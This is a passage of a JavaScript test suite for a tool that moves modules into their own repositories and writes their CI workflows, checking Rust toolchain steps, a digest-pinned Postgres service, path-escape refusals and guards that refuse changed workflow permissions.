  refusal(() => moveModule({ module: 'rusty', from: fixture.main, ref: 'HEAD', target: path.join(scratch(), 'o'), template: makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER }) }, quiet), /modules\/rusty\/src\/lib\.rs line 1: '\.\.\/\.\.\/\.\.\/packages\/x\/table\.json' leaves the module's folder/);
});

test('a module that fills the limiter role gets a Postgres service, by its digest, in its check job, and its address given to the check; another role\'s check workflow is the template\'s; a template without the places is refused by name', () => {
  const fixture = makeRoleCheckout();
  const rust = { name: '@lf/rusty-module', private: true, version: '0.1.0', scripts: { 'build:component': 'node build.mjs', test: 'cargo test --locked --lib' }, lf: { name: '@lf/rusty', role: 'limiter', component: 'dist/rusty.wasm', reaches: [] } };
  put(fixture.main, 'role-modules/rusty/package.json', `${JSON.stringify(rust, null, 2)}\n`);
  put(fixture.main, 'role-modules/rusty/Cargo.toml', '[package]\nname = "rusty"\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a limiter');
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const target = path.join(scratch(), 'rusty');
  moveModule({ module: 'rusty', from: fixture.main, ref, target, template: makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER }) }, quiet);
  const written = fs.readFileSync(path.join(target, '.github/workflows/check.yml'), 'utf8');
  const check = parseWorkflow(written).jobs.check;
  assert.equal(check.services.postgres.image, KIT_DATABASE.image);
  assert.match(KIT_DATABASE.image, /^postgres@sha256:[0-9a-f]{64}$/);
  assert.equal(check.services.postgres.env.POSTGRES_HOST_AUTH_METHOD, 'trust', 'no password is written into the workflow');
  assert.deepEqual(check.services.postgres.ports, ['127.0.0.1:5432:5432']);
  assert.equal(check.steps.find((each) => each.run === 'scripts/check-module.sh "$FOLDER"').env.LF_KIT_DATABASE_URL, 'postgres://postgres@127.0.0.1:5432/postgres?sslmode=disable');
  assert.deepEqual(actionsNotPinned(written), []);
  assert.match(fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8'), /give its address in `LF_KIT_DATABASE_URL`: the run leaves its rows there\..*Without `LF_KIT_DATABASE_URL` the check fails at `modules test` and says so\./);
  const rolly = path.join(scratch(), 'rolly');
  moveModule({ module: 'rolly', from: fixture.main, ref, target: rolly, template: makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER }) }, quiet);
  assert.equal(fs.readFileSync(path.join(rolly, '.github/workflows/check.yml'), 'utf8'), CHECK_WITH_FOLDER);
  assert.doesNotMatch(fs.readFileSync(path.join(rolly, 'CONTRIBUTING.md'), 'utf8'), /LF_KIT_DATABASE_URL/);
  refusal(() => moveModule({ module: 'rusty', from: fixture.main, ref, target: path.join(scratch(), 'o'), template: makeTemplate() }, quiet), /check\.yml has 0 places of a step with "FOLDER: \$\{\{ matrix\.folder \}\}" in its env.*a module that fills the limiter role needs a database service in its check job/);
});

const TOOLCHAIN_STEP = 'The Rust toolchain the module pins is present';
const TOOLCHAIN_RUN = 'rustup show active-toolchain || rustup toolchain install';

test('a module with a Cargo.toml gets one step that makes its pinned Rust toolchain present, directly before the step that builds, in the check job and in the release workflow\'s test and verify jobs', () => {
  const fixture = makeRoleCheckout();
  const rust = { name: '@lf/rusty-module', private: true, version: '0.1.0', scripts: { 'build:component': 'node build.mjs' }, lf: { name: '@lf/rusty', role: 'models', component: 'dist/rusty.wasm', reaches: [] } };
  put(fixture.main, 'role-modules/rusty/package.json', `${JSON.stringify(rust, null, 2)}\n`);
  put(fixture.main, 'role-modules/rusty/Cargo.toml', '[package]\nname = "rusty"\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a rust module');
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const target = path.join(scratch(), 'rusty');
  moveModule({ module: 'rusty', from: fixture.main, ref, target, template: makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER }) }, quiet);
  const stepsOf = (file, job) => parseWorkflow(fs.readFileSync(path.join(target, file), 'utf8')).jobs[job].steps;
  const check = stepsOf('.github/workflows/check.yml', 'check');
  assert.equal(check.filter((each) => each.name === TOOLCHAIN_STEP).length, 1);
  assert.deepEqual(check.map((each) => each.name), [TOOLCHAIN_STEP, 'Check ${{ matrix.folder }}']);
  assert.equal(check[0].run, TOOLCHAIN_RUN);
  assert.equal(check[0]['working-directory'], '${{ matrix.folder }}');
  const test = stepsOf('.github/workflows/publish.yml', 'test');
  assert.deepEqual(test.map((each) => each.name), [TOOLCHAIN_STEP, 'Install (only the install scripts pnpm.onlyBuiltDependencies names run), unit tests']);
  assert.match(test[0].run, /^cd "modules\/\$\{GITHUB_REF_NAME%-v\*\}"\n/);
  assert.ok(test[0].run.trimEnd().endsWith(TOOLCHAIN_RUN));
  const verify = stepsOf('.github/workflows/publish.yml', 'verify');
  assert.deepEqual(verify.map((each) => each.name), [TOOLCHAIN_STEP, BUILD_STEP_OF_RELEASE_JOB.verify]);
  assert.equal(verify[0].run, TOOLCHAIN_RUN);
  assert.equal(verify[0]['working-directory'], '${{ steps.module.outputs.folder }}');
  assert.deepEqual(actionsNotPinned(fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8')), []);
});

test('a TypeScript module\'s written workflows do not change by one byte: no toolchain step, check.yml and publish.yml as the template has them', () => {
  const fixture = makeRoleCheckout();
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const template = makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER });
  const target = path.join(scratch(), 'rolly');
  moveModule({ module: 'rolly', from: fixture.main, ref, target, template }, quiet);
  for (const file of ['.github/workflows/check.yml', '.github/workflows/publish.yml']) {
    assert.ok(fs.readFileSync(path.join(target, file)).equals(fs.readFileSync(path.join(template, file))), `${file} equals the template's`);
  }
});

// A module with a Cargo.toml moved with the template the test names: `role` is the one it fills, `real` writes the real template's two workflows (kept in fixtures/release-template) instead of the stand ins.
function movedRustModule({ role, real = false, publishWorkflow }) {
  const fixture = makeRoleCheckout();
  const rust = { name: '@lf/rusty-module', private: true, version: '0.1.0', scripts: { 'build:component': 'node build.mjs', test: 'cargo test --locked --lib' }, lf: { name: '@lf/rusty', role, component: 'dist/rusty.wasm', reaches: [] } };
  put(fixture.main, 'role-modules/rusty/package.json', `${JSON.stringify(rust, null, 2)}\n`);
  put(fixture.main, 'role-modules/rusty/Cargo.toml', '[package]\nname = "rusty"\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a rust module');
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const template = makeTemplate(real ? { checkWorkflow: REAL_CHECK, publishWorkflow: REAL_PUBLISH } : { checkWorkflow: CHECK_WITH_FOLDER, publishWorkflow });
  const attempt = (name = 'rusty') => () => moveModule({ module: name, from: fixture.main, ref, target: path.join(scratch(), 'o'), template, release: '0.18.0', installScriptsTable: {} }, quiet);
  const moved = (name) => {
    const target = path.join(scratch(), name);
    moveModule({ module: name, from: fixture.main, ref, target, template, release: '0.18.0', installScriptsTable: {} }, quiet);
    return target;
  };
  return { fixture, ref, template, attempt, moved: () => moved('rusty'), movedTypeScript: () => moved('rolly') };
}
const REAL_PUBLISH = fs.readFileSync(path.join(here, 'fixtures/release-template/publish.yml'), 'utf8');
const REAL_CHECK = fs.readFileSync(path.join(here, 'fixtures/release-template/check.yml'), 'utf8');
const RUST_TEST_STEP_NAME = 'Install (only the install scripts pnpm.onlyBuiltDependencies names run), unit tests';

test('a module with a Cargo.toml has its release workflow\'s test job install and run `corepack pnpm test`, with no type check line and no flag: its test script is cargo\'s, which reads no jest flag', () => {
  const target = movedRustModule({ role: 'models' }).moved();
  const written = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  const steps = parseWorkflow(written).jobs.test.steps;
  assert.deepEqual(steps.map((each) => each.name), [TOOLCHAIN_STEP, RUST_TEST_STEP_NAME]);
  assert.equal(steps[1].run, 'folder="modules/${GITHUB_REF_NAME%-v*}"\ncorepack pnpm install --frozen-lockfile\ncd "$folder"\ncorepack pnpm test\n');
  assert.doesNotMatch(written, /code:type-check|--maxWorkers/);
  // The real template's step, not only the stand in.
  const real = fs.readFileSync(path.join(movedRustModule({ role: 'models', real: true }).moved(), '.github/workflows/publish.yml'), 'utf8');
  assert.equal(parseWorkflow(real).jobs.test.steps.at(-1).run, steps[1].run);
  assert.doesNotMatch(real, /code:type-check|--maxWorkers/);
  // A TypeScript module keeps both lines.
  const typescript = parseWorkflow(fs.readFileSync(path.join(movedRustModule({ role: 'models' }).movedTypeScript(), '.github/workflows/publish.yml'), 'utf8')).jobs.test.steps.at(-1);
  assert.match(typescript.run, /corepack pnpm code:type-check\ncorepack pnpm test -- --maxWorkers=2\n$/);
});

test('a template whose test job step is not the one the move rewrites for a Rust module is refused by name, never written as it was', () => {
  const different = releaseWorkflowOf(['test', 'verify', 'judge', 'push-component', 'publish']).replace('          corepack pnpm code:type-check\n', '');
  refusal(movedRustModule({ role: 'models', publishWorkflow: different }).attempt(), /publish\.yml has 0 places of the step "Install \(only the install scripts pnpm\.onlyBuiltDependencies names run\), type-check, unit tests" with its run lines "corepack pnpm code:type-check" and "corepack pnpm test -- --maxWorkers=2" in its job "test"; a module with a Cargo\.toml runs cargo's tests, which read no such flag, at exactly one/);
});

test('a module that fills the limiter role gets the check job\'s Postgres service and LF_KIT_DATABASE_URL in its release workflow\'s verify job too, one definition for both; another role gets neither; a template without the place is refused by name', () => {
  const written = (target, file) => parseWorkflow(fs.readFileSync(path.join(target, file), 'utf8'));
  for (const real of [false, true]) {
    const target = movedRustModule({ role: 'limiter', real }).moved();
    const check = written(target, '.github/workflows/check.yml').jobs.check;
    const verify = written(target, '.github/workflows/publish.yml').jobs.verify;
    assert.deepEqual(verify.services, check.services, `real template ${real}: the same service`);
    assert.equal(verify.services.postgres.image, KIT_DATABASE.image);
    assert.deepEqual(verify.services.postgres.ports, ['127.0.0.1:5432:5432']);
    const step = verify.steps.find((each) => each.run === 'scripts/check-module.sh "$FOLDER"');
    assert.equal(step.env.LF_KIT_DATABASE_URL, check.steps.find((each) => each.run === 'scripts/check-module.sh "$FOLDER"').env.LF_KIT_DATABASE_URL);
    assert.equal(step.env.FOLDER, '${{ steps.module.outputs.folder }}');
    for (const job of ['test', 'judge', 'push-component', 'publish']) assert.equal(written(target, '.github/workflows/publish.yml').jobs[job].services, undefined, `${job} has no service`);
  }
  const other = written(movedRustModule({ role: 'models' }).moved(), '.github/workflows/publish.yml').jobs.verify;
  assert.equal(other.services, undefined);
  assert.equal(other.steps.find((each) => each.run === 'scripts/check-module.sh "$FOLDER"').env.LF_KIT_DATABASE_URL, undefined);
  const noEnv = releaseWorkflowOf(['test', 'verify', 'judge', 'push-component', 'publish']).replace('        env:\n          FOLDER: ${{ steps.module.outputs.folder }}\n', '');
  refusal(movedRustModule({ role: 'limiter', publishWorkflow: noEnv }).attempt(), /publish\.yml has 0 places of a step with "FOLDER: \$\{\{ steps\.module\.outputs\.folder \}\}" in its env.*a module that fills the limiter role needs a database service in its verify job/);
});

test('the release workflow of the Rust limiter differs from a TypeScript module\'s in the test and verify jobs alone: the top, the jobs judge, push-component and publish, and every permissions block are the same', () => {
  const rust = movedRustModule({ role: 'limiter', real: true });
  const limiter = fs.readFileSync(path.join(rust.moved(), '.github/workflows/publish.yml'), 'utf8');
  const typescript = fs.readFileSync(path.join(rust.movedTypeScript(), '.github/workflows/publish.yml'), 'utf8');
  const top = (text) => text.slice(0, text.indexOf('\njobs:\n'));
  const jobText = (text, job) => text.slice(text.indexOf(`\n  ${job}:\n`), text.indexOf(`\n  ${RELEASE_JOB_AFTER[job]}:\n`));
  const RELEASE_JOB_AFTER = { test: 'verify', verify: 'judge', judge: 'push-component', 'push-component': 'publish', publish: null };
  assert.equal(top(limiter), top(typescript), 'name, triggers, top level permissions, concurrency and env');
  assert.match(top(limiter), /\npermissions: \{\}\n/);
  assert.match(top(limiter), /\nconcurrency:\n/);
  for (const job of ['judge', 'push-component']) assert.equal(jobText(limiter, job), jobText(typescript, job), `${job} is byte for byte equal`);
  assert.equal(limiter.slice(limiter.indexOf('\n  publish:\n')), typescript.slice(typescript.indexOf('\n  publish:\n')), 'publish, to the end of the file, is byte for byte equal');
  const [a, b] = [parseWorkflow(limiter), parseWorkflow(typescript)];
  assert.deepEqual(a.permissions, b.permissions);
  assert.deepEqual(Object.keys(a.jobs), Object.keys(b.jobs));
  for (const job of Object.keys(a.jobs)) assert.deepEqual(a.jobs[job].permissions, b.jobs[job].permissions, `${job} holds the same rights`);
  assert.deepEqual(a.jobs.publish, b.jobs.publish);
  assert.deepEqual(a.jobs.judge, b.jobs.judge);
  assert.deepEqual(a.jobs['push-component'], b.jobs['push-component']);
  const permissionLines = (text) => text.split('\n').flatMap((line, at) => (/^\s*permissions:/.test(line) ? [`${at}:${line}`] : []));
  assert.deepEqual(permissionLines(limiter).map((each) => each.replace(/^\d+:/, '')), permissionLines(typescript).map((each) => each.replace(/^\d+:/, '')));
  // The lines that differ at all lie in the test and verify jobs.
  const lines = limiter.split('\n');
  const start = lines.indexOf('  judge:');
  assert.ok(start > 0);
  assert.equal(lines.slice(start).join('\n'), typescript.split('\n').slice(typescript.split('\n').indexOf('  judge:')).join('\n'));
});

test('the written release workflow of a TypeScript module is the real template\'s, byte for byte, for any role', () => {
  const rust = movedRustModule({ role: 'limiter', real: true });
  for (const file of ['.github/workflows/publish.yml', '.github/workflows/check.yml']) {
    assert.ok(fs.readFileSync(path.join(rust.movedTypeScript(), file)).equals(fs.readFileSync(path.join(rust.template, file))), `${file} equals the template's`);
  }
});

test('the rule on images and actions (a digest, a 40 character hash) passes over the written Rust limiter\'s release workflow, and names the verify job\'s service when its image is a tag', () => {
  const written = fs.readFileSync(path.join(movedRustModule({ role: 'limiter', real: true }).moved(), '.github/workflows/publish.yml'), 'utf8');
  assert.deepEqual(actionsNotPinned(written), []);
  refuseTaggedActions(written, 'the workflow');
  assert.ok(written.includes(`image: ${KIT_DATABASE.image}`));
  const tagged = written.replace(`image: ${KIT_DATABASE.image}`, 'image: postgres:16');
  assert.deepEqual(actionsNotPinned(tagged), [{ job: 'verify', service: 'postgres', action: 'postgres:16' }]);
  refusal(() => refuseTaggedActions(tagged, 'the workflow'), /job verify service postgres postgres:16/);
});

test('a template without the step to write the toolchain step before is refused by name, for the check job and for each job of the release workflow', () => {
  const fixture = makeRoleCheckout();
  const rust = { name: '@lf/rusty-module', private: true, version: '0.1.0', scripts: { 'build:component': 'node build.mjs' }, lf: { name: '@lf/rusty', role: 'models', component: 'dist/rusty.wasm', reaches: [] } };
  put(fixture.main, 'role-modules/rusty/package.json', `${JSON.stringify(rust, null, 2)}\n`);
  put(fixture.main, 'role-modules/rusty/Cargo.toml', '[package]\nname = "rusty"\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a rust module');
  const ref = git(fixture.main, 'rev-parse', 'HEAD').trim();
  const attempt = (template) => () => moveModule({ module: 'rusty', from: fixture.main, ref, target: path.join(scratch(), 'o'), template }, quiet);
  refusal(attempt(makeTemplate()), /check\.yml has 0 steps named "Check \$\{\{ matrix\.folder \}\}" in its job "check"; a module with a Cargo\.toml needs its pinned Rust toolchain made present before that step, at exactly one/);
  const twice = `${CHECK_WITH_FOLDER}${CHECK_WITH_FOLDER.slice(CHECK_WITH_FOLDER.indexOf('      - name: Check'))}`;
  refusal(attempt(makeTemplate({ checkWorkflow: twice })), /check\.yml has 2 steps named "Check \$\{\{ matrix\.folder \}\}" in its job "check"/);
  const without = (name) => releaseWorkflowOf(['test', 'verify', 'judge', 'push-component', 'publish']).replace(BUILD_STEP_TEXT[name === BUILD_STEP_OF_RELEASE_JOB.test ? 'test' : 'verify'], '      - run: echo renamed\n');
  refusal(attempt(makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER, publishWorkflow: without(BUILD_STEP_OF_RELEASE_JOB.test) })), /publish\.yml has 0 steps named "Install \(only the install scripts pnpm\.onlyBuiltDependencies names run\), type-check, unit tests" in its job "test"/);
  refusal(attempt(makeTemplate({ checkWorkflow: CHECK_WITH_FOLDER, publishWorkflow: without(BUILD_STEP_OF_RELEASE_JOB.verify) })), /publish\.yml has 0 steps named "Check, build and pack, from this checkout" in its job "verify"/);
});

// ---- each change is made inside the one job it is meant for ----------------

const OLD_TEST_STEP = BUILD_STEP_TEXT.test;
const RUST_TEST_STEP_TEXT = `      - name: ${RUST_TEST_STEP_NAME}\n        run: |\n          folder="modules/\${GITHUB_REF_NAME%-v*}"\n          corepack pnpm install --frozen-lockfile\n          cd "$folder"\n          corepack pnpm test\n`;
// The reread's own input: the test job is already in its final form, and the publish job (which holds id-token: write) holds the old test lines.
const PUBLISH_HOLDING_THE_OLD_TEST_LINES = REAL_PUBLISH.replace(OLD_TEST_STEP, RUST_TEST_STEP_TEXT).replace('      - name: Stage on npm\n', `${OLD_TEST_STEP}      - name: Stage on npm\n`);
const jobTextOf = (text, job) => {
  const start = text.indexOf(`\n  ${job}:\n`);
  const next = text.slice(start + 1).search(/\n {2}[a-z-]+:\n/);
  return text.slice(start, next < 0 ? undefined : start + 1 + next);
};

test('the Cargo test rewrite is made inside the test job: the reread\'s template (test already final, publish holding the old test lines) is refused, never written with publish rewritten', () => {
  assert.ok(PUBLISH_HOLDING_THE_OLD_TEST_LINES.includes(OLD_TEST_STEP) && PUBLISH_HOLDING_THE_OLD_TEST_LINES.includes(RUST_TEST_STEP_TEXT), 'the input is the one the reread traced');
  refusal(() => releaseWorkflowWithCargoTest(PUBLISH_HOLDING_THE_OLD_TEST_LINES, 'T'), /publish\.yml has 0 places of the step .* in its job "test"/);
  refusal(movedRustModule({ role: 'models', publishWorkflow: PUBLISH_HOLDING_THE_OLD_TEST_LINES }).attempt(), /publish\.yml has 0 (places of the step|steps named) .* in its job "test"/);
});

test('a template whose publish job holds a step named like the toolchain step\'s anchor, with the old test lines too, is written with the publish job untouched', () => {
  const holding = REAL_PUBLISH.replace('      - name: Stage on npm\n', `${OLD_TEST_STEP}      - name: Stage on npm\n`);
  assert.equal(holding.split(BUILD_STEP_OF_RELEASE_JOB.test).length - 1, 2, 'the anchor is in two jobs');
  for (const role of ['models', 'limiter']) {
    const written = fs.readFileSync(path.join(movedRustModule({ role, publishWorkflow: holding }).moved(), '.github/workflows/publish.yml'), 'utf8');
    assert.equal(jobTextOf(written, 'publish'), jobTextOf(holding, 'publish'), `${role}: publish is the template's, byte for byte`);
    assert.ok(jobTextOf(written, 'publish').includes('corepack pnpm code:type-check'), 'its old lines are still there');
    assert.deepEqual(parseWorkflow(written).jobs.test.steps.slice(-2).map((each) => each.name), [TOOLCHAIN_STEP, RUST_TEST_STEP_NAME]);
  }
});

test('a job the move expects and does not find is refused by name, for each change it makes', () => {
  const renamed = (job) => REAL_PUBLISH.replace(`\n  ${job}:\n`, `\n  ${job}-renamed:\n`);
  for (const [job, file] of [['test', '.github/workflows/publish.yml'], ['verify', '.github/workflows/publish.yml']]) {
    refusal(() => workflowWithRustToolchain(renamed(job), file, 'T'), new RegExp(`publish\\.yml has 0 jobs named "${job}"`));
  }
  refusal(() => workflowWithDatabase(renamed('verify'), '.github/workflows/publish.yml', 'T'), /publish\.yml has 0 jobs named "verify"/);
  refusal(() => workflowWithDatabase(REAL_CHECK.replace('\n  check:\n', '\n  checking:\n'), '.github/workflows/check.yml', 'T'), /check\.yml has 0 jobs named "check"/);
  refusal(() => releaseWorkflowWithCargoTest(renamed('test'), 'T'), /publish\.yml has 0 jobs named "test"/);
});

test('the database address is found inside the verify job: a check step of that kind in another job is not given it', () => {
  const other = REAL_PUBLISH.replace('      - name: Stage on npm\n', '      - name: Check, build and pack, from this checkout\n        env:\n          FOLDER: ${{ steps.module.outputs.folder }}\n        run: scripts/check-module.sh "$FOLDER"\n      - name: Stage on npm\n');
  assert.equal(other.split('        run: scripts/check-module.sh "$FOLDER"\n').length - 1, 2);
  const written = workflowWithDatabase(other, '.github/workflows/publish.yml', 'T');
  assert.equal(jobTextOf(written, 'publish'), jobTextOf(other, 'publish'));
  assert.ok(jobTextOf(written, 'verify').includes(KIT_DATABASE.variable));
});

// ---- the move holds what must not change, for any template -------------------

const PUBLISH_FILE = '.github/workflows/publish.yml';
const guard = (written, { template = REAL_PUBLISH, jobs = ['test', 'verify'], file = PUBLISH_FILE } = {}) => () => refuseUnnamedWorkflowChanges({ template, written, file, templateRoot: 'T', jobs });

test('the move refuses a written workflow whose top or any job it does not name differs from the template\'s, by workflow, job and first differing line', () => {
  guard(REAL_PUBLISH)();
  const changedPublish = REAL_PUBLISH.replace('      - name: Stage on npm\n', '      - name: Stage on npm\n        if: always()\n');
  refusal(guard(changedPublish), /publish\.yml.*job publish.*line \d+.*if: always\(\)/s);
  const lineOfStage = REAL_PUBLISH.split('\n').indexOf('      - name: Stage on npm') + 2;
  refusal(guard(changedPublish), new RegExp(`line ${lineOfStage}\\b`));
  refusal(guard(REAL_PUBLISH.replace('permissions: {}\n', 'permissions: write-all\n')), /publish\.yml.*its top.*permissions: \{\}/s);
  refusal(guard(REAL_PUBLISH.replace('\n  judge:\n', '\n  judging:\n')), /publish\.yml.*job judge/s);
  refusal(guard(REAL_PUBLISH.replace('\n  verify:\n', '\n  checking:\n')), /publish\.yml.*job verify/s);
  refusal(guard(REAL_PUBLISH, { jobs: ['test', 'verfy'] }), /job verfy/);
  // The header line that says which packages' install scripts run is written for every module.
  guard(REAL_PUBLISH.replace(/^# The packages it names: .*$/m, '# The packages it names: sharp (reason).'))();
});

test('in the jobs the move names, no permissions line, environment line, uses line or if line may differ; the other lines may', () => {
  const verify = jobTextOf(REAL_PUBLISH, 'verify');
  const inVerify = (from, to) => REAL_PUBLISH.replace(verify, verify.replace(from, to));
  const permissionsLine = verify.match(/\n( +permissions:.*)\n/)[1];
  assert.ok(verify.includes(permissionsLine));
  refusal(guard(inVerify(permissionsLine, `${permissionsLine}\n      id-token: write`)), /job verify.*permissions/s);
  refusal(guard(inVerify('contents: read', 'contents: write')), /job verify.*contents: (read|write)/s);
  refusal(guard(inVerify('    steps:\n', '    environment: production\n    steps:\n')), /job verify.*environment: production/s);
  refusal(guard(inVerify('    steps:\n', '    if: always()\n    steps:\n')), /job verify.*if: always\(\)/s);
  const uses = verify.match(/\n( +- uses: .*)\n/)[1];
  refusal(guard(inVerify(uses, uses.replace(/@[0-9a-f]{40}.*/, '@v4'))), /job verify.*uses: /s);
  guard(inVerify('    steps:\n', '    services:\n      x:\n        image: y\n    steps:\n'))();
  guard(inVerify('        run: scripts/check-module.sh "$FOLDER"\n', '        run: scripts/check-module.sh "$FOLDER" --more\n'))();
});

test('a limiter moved with a template whose verify job is renamed is refused by name, and the reread\'s template is refused whole', () => {
  const renamed = REAL_PUBLISH.replace('\n  verify:\n', '\n  verification:\n');
  refusal(movedRustModule({ role: 'limiter', publishWorkflow: renamed }).attempt(), /publish\.yml.*verify/s);
  refusal(movedRustModule({ role: 'limiter', publishWorkflow: PUBLISH_HOLDING_THE_OLD_TEST_LINES }).attempt(), /publish\.yml/);
});

test('a service or container image is held to its digest as an action is: a tag alone, a short digest or a digest in capitals is refused by name', () => {
  const DIGEST = 'b'.repeat(64);
  const job = (lines) => `jobs:\n  check:\n    runs-on: ubuntu-latest\n${lines.map((line) => `    ${line}\n`).join('')}    steps:\n      - run: echo\n`;
  for (const text of [job(['services:', '  pg:', `    image: postgres@sha256:${DIGEST}`]), job([`container: node@sha256:${DIGEST}`]), job(['container:', `  image: ghcr.io/a/b@sha256:${DIGEST}`])]) assert.deepEqual(actionsNotPinned(text), [], text);
  for (const [text, found] of [
    [job(['services:', '  pg:', '    image: postgres:16']), [{ job: 'check', service: 'pg', action: 'postgres:16' }]],
    [job(['services:', '  pg:', '    image: postgres']), [{ job: 'check', service: 'pg', action: 'postgres' }]],
    [job(['services:', '  pg:', `    image: postgres@sha256:${DIGEST.slice(1)}`]), [{ job: 'check', service: 'pg', action: `postgres@sha256:${DIGEST.slice(1)}` }]],
    [job(['services:', '  pg:', `    image: postgres@sha256:${DIGEST.toUpperCase()}`]), [{ job: 'check', service: 'pg', action: `postgres@sha256:${DIGEST.toUpperCase()}` }]],
    [job(['services:', '  pg:', `    image: postgres:16@sha256:${DIGEST}x`]), [{ job: 'check', service: 'pg', action: `postgres:16@sha256:${DIGEST}x` }]],
    [job(['container: node:24']), [{ job: 'check', container: true, action: 'node:24' }]],
  ]) assert.deepEqual(actionsNotPinned(text), found, text);
  refusal(() => refuseTaggedActions(job(['services:', '  pg:', '    image: postgres:16']), 'the template\'s check.yml'), /names an action by a name that can move.*: job check service pg postgres:16\..*each service or container image by its digest/);
});

test('a name found under both modules/ and role-modules/ is refused, and the refusal names both', () => {
  const fixture = makeRoleCheckout();
  put(fixture.main, 'role-modules/foo/package.json', '{}');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'twice');
  refusal(() => moveModule({ module: 'foo', from: fixture.main, ref: 'HEAD', target: path.join(scratch(), 'o'), template: makeTemplate() }, quiet), /both modules\/foo and role-modules\/foo exist/);
});

test('a block of a page may hold another', () => {
  assert.equal(render('{{#unless a}}\n{{#if b}}\nboth\n{{/if}}\n{{/unless}}\n', { a: false, b: true }), 'both\n');
  assert.equal(render('{{#unless a}}\n{{#if b}}\nboth\n{{/if}}\n{{/unless}}\n', { a: true, b: true }), '');
});

test('second pass: a name compared with ".." is no path, and ".." handed to a call still is', () => {
  const written = (source) => new Map([['modules/foo/a.ts', Buffer.from(source)]]);
  checkResult(written(`if (segment === '..') return 'holds a ".." part';\nif (segment !== '..') return 2;\n`), { moduleDir: 'modules/foo' });
  refusal(() => checkResult(written("const up = path.join(base, '..');\n"), { moduleDir: 'modules/foo' }), /line 1: '\.\.' leaves the module's folder/);
  refusal(() => checkResult(written("const up = '..';\n"), { moduleDir: 'modules/foo' }), /line 1: '\.\.' leaves the module's folder/);
});

test('write-notice runs when it is started by a path through a symlink', () => {
  const link = path.join(scratch(), 'linked');
  fs.symlinkSync(here, link);
  // /var is a link to /private/var on a Mac, and check-module.sh gives the script the first spelling.
  const result = spawnSync('node', [path.join(link, 'write-notice.mjs')], { encoding: 'utf8' });
  assert.equal(result.status, 2);
  assert.match(result.stderr, /usage: node scripts\/write-notice\.mjs/);
});

test('programs.mjs names only the newest release for a module that fills a role, and asks the tool nothing', () => {
  const root = fs.realpathSync(scratch());
  put(root, 'scripts/programs.mjs', fs.readFileSync(path.join(here, 'programs.mjs'), 'utf8'));
  put(root, 'programs.json', JSON.stringify({ newest: '0.18.0', tooling: '0.18.0', minors: {} }));
  put(root, 'modules/foo/package.json', JSON.stringify({ name: '@lf/foo-module', lf: { name: '@lf/foo', role: 'files' } }));
  const out = execFileSync(process.execPath, [path.join(root, 'scripts/programs.mjs'), path.join(root, 'modules/foo')], { encoding: 'utf8', env: { ...process.env, LF_PROGRAMS: '/nonexistent/listen-fire' } });
  assert.equal(out, '0.18.0 newest\n');
});

// ---- the proof's decisions about what a module is ---------------------------

const readModule = (root, folder, field) => spawnSync(process.execPath, [path.join(root, 'scripts/read-module.mjs'), path.join(root, 'modules', folder), field], { encoding: 'utf8' });
const rootWithModule = (name, manifest) => {
  const root = fs.realpathSync(scratch());
  put(root, 'scripts/read-module.mjs', fs.readFileSync(path.join(here, 'read-module.mjs'), 'utf8'));
  put(root, `modules/${name}/package.json`, JSON.stringify(manifest));
  return root;
};

test('npm-package: an adapter is one unless it fills a role, and an adapter that says private is refused by name', () => {
  const adapter = rootWithModule('foo', { name: '@listen-fire/foo', lf: { name: '@lf/foo', component: 'dist/foo.wasm' } });
  assert.equal(readModule(adapter, 'foo', 'npm-package').stdout, 'true\n');
  const role = rootWithModule('foo', { name: '@lf/foo-module', private: true, lf: { name: '@lf/foo', role: 'files', component: 'dist/foo.wasm' } });
  assert.equal(readModule(role, 'foo', 'npm-package').stdout, 'false\n');
  const hidden = rootWithModule('foo', { name: '@listen-fire/foo', private: true, lf: { name: '@lf/foo', component: 'dist/foo.wasm' } });
  const refused = readModule(hidden, 'foo', 'npm-package');
  assert.equal(refused.status, 1);
  assert.match(refused.stderr, /An adapter is published as an npm package: `private` is set in modules\/foo\/package\.json/);
});

// check-module.sh with the install and the build faked: corepack and listen-fire are programs that succeed and say nothing.
const checkModuleRoot = (manifest) => {
  const root = fs.realpathSync(scratch());
  for (const file of ['check-module.sh', 'read-module.mjs', 'program.sh', 'sha256.mjs', 'programs.mjs']) put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
  fs.chmodSync(path.join(root, 'scripts/check-module.sh'), 0o755);
  // The NOTICE it makes is whatever is there: this test is about the scripts' steps, not the notice.
  put(root, 'scripts/write-notice.mjs', "import fs from 'node:fs';\nprocess.stdout.write(fs.readFileSync(new URL('../NOTICE', import.meta.url)));\n");
  put(root, 'programs.json', JSON.stringify({ newest: '0.18.0', tooling: '0.18.0', minors: {} }));
  put(root, 'package.json', JSON.stringify({ private: true, pnpm: { onlyBuiltDependencies: [] } }));
  put(root, 'pnpm-lock.yaml', 'lockfileVersion: 9\n');
  // The audit check is tested on its own (audit-overrides.mjs); here it is a script that says it ran, and succeeds.
  put(root, 'scripts/audit-overrides.mjs', "import fs from 'node:fs';\nfs.appendFileSync(new URL('../audit-ran.txt', import.meta.url), `${process.argv.slice(2).join(' ')}\\n`);\nprocess.exit(process.env.AUDIT_EXIT === undefined ? 0 : Number(process.env.AUDIT_EXIT));\n");
  put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides: {} }));
  put(root, 'NOTICE', 'notice\n');
  put(root, 'bin/corepack', '#!/bin/sh\nexit 0\n');
